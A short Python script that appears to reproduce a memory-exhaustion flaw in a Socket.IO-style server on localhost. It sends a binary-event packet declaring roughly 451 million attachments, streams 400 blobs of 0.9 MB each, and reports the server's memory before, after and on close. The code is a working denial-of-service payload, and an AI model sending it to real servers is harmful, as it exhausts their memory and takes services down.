import json, time, uuid, websocket, os, subprocess
def rss():
    out = subprocess.run("for p in $(pgrep -g $(cat app11.pid)); do awk '/VmRSS/{print $2}' /proc/$p/status; done", shell=True, capture_output=True, text=True).stdout.split()
    return max(int(x) for x in out) // 1024
ws = websocket.create_connection("ws://localhost:8953/_event/?EIO=4&transport=websocket&token=" + str(uuid.uuid4()), timeout=5)
ws.recv(); ws.send("40/_event,{}"); time.sleep(0.5)
print("rss before MB", rss())
ws.send('451000000-/_event,["event",{"name":"x","payload":{"a":{"_placeholder":true,"num":0}}}]')
blob = b"\x00" * 900000
for i in range(400): ws.send_binary(blob)
time.sleep(2); print("rss after 400 x 0.9MB attachments MB", rss())
ws.close(); time.sleep(2); print("rss after close MB", rss())
